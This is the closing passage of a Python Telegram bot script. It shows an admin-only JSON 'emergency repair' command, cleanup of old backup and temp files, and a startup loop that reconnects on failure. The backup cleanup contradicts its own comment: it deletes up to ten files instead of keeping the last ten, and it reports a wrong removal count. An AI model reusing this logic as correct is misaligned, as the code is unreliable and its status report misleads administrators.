        
        await event.reply("🔧 **JSON Repair Results:**\n\n" + "\n".join(results))
        
    except Exception as e:
        await event.reply(f"❌ Error: {e}")
        
@client.on(events.NewMessage(pattern='/emergency_repair'))
async def emergency_repair(event):
    if event.sender_id not in ADMIN_ID:
        return await event.reply("🚫 Admin only!")
    
    msg = await event.reply("🛠️ **EMERGENCY JSON REPAIR IN PROGRESS**\n\nThis may take a moment...")
    
    files_to_repair = [SITE_FILE, PREMIUM_FILE, FREE_FILE, KEYS_FILE, BANNED_FILE]
    results = []
    
    for filename in files_to_repair:
        if os.path.exists(filename):
            # Check file size
            size = os.path.getsize(filename)
            
            # Read first few bytes to check for corruption
            async with aiofiles.open(filename, 'r') as f:
                preview = await f.read(100)
            
            has_brackets = '{' in preview and '}' in preview
            
            # Attempt repair
            original_data = await load_json(filename)  # This will trigger auto-repair
            
            # Save with atomic method
            await save_json(filename, original_data)
            
            new_size = os.path.getsize(filename)
            
            status = "✅ REPAIRED" if size != new_size else "✅ CLEAN"
            results.append(f"{status} `{filename}` ({len(original_data)} entries)")
        else:
            results.append(f"⚠️ MISSING `{filename}`")
    
    # Also clean up old backup files
    backup_files = [f for f in os.listdir('.') if f.endswith('.corrupted_backup_')]
    for backup in backup_files[:10]:  # Keep last 10 backups
        try:
            os.remove(backup)
        except:
            pass
    
    report = "🔧 **EMERGENCY REPAIR COMPLETE**\n\n" + "\n".join(results)
    report += f"\n\n📊 **Cleanup:** Removed {len(backup_files) - min(10, len(backup_files))} old backups"
    report += "\n\n⚡ **Bot should now function normally.**"
    
    await msg.edit(report)

async def main():
    await initialize_files()
    print("𝘽𝙊𝙏 𝙍𝙐𝙉𝙉𝙄𝙉𝙂 💨")
    
    # Clean up old temp files on startup
    for fname in os.listdir():
        if fname.startswith("temp_sites_") and fname.endswith(".json"):
            try:
                # Check if file is expired
                async with aiofiles.open(fname, "r") as f:
                    data = json.loads(await f.read())
                    if time.time() > data.get("expiry", 0):
                        os.remove(fname)
            except:
                try:
                    os.remove(fname)
                except:
                    pass
    
    # Test connection first
    try:
        print("Testing connection to Telegram...")
        await client.start(bot_token=BOT_TOKEN)
        me = await client.get_me()
        print(f"Bot started successfully as @{me.username}")
        
        # Send startup message to admin
        for admin_id in ADMIN_ID:
            try:
                await client.send_message(admin_id, "🤖 Bot started successfully on VPS!")
            except:
                pass
                
        print("Bot is now running...")
        await client.run_until_disconnected()
    except Exception as e:
        print(f"Error starting bot: {e}")
        print("Trying to reconnect in 10 seconds...")
        await asyncio.sleep(10)
        await main()

if __name__ == "__main__":
    # Set event loop policy for better VPS compatibility
    if sys.platform.startswith('win'):
        asyncio.set_event_loop_policy(asyncio.WindowsProactorEventLoopPolicy())
    
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("Bot stopped by user")
    except Exception as e:
        print(f"Fatal error: {e}")
        print("Restarting in 5 seconds...")
        time.sleep(5)
        asyncio.run(main())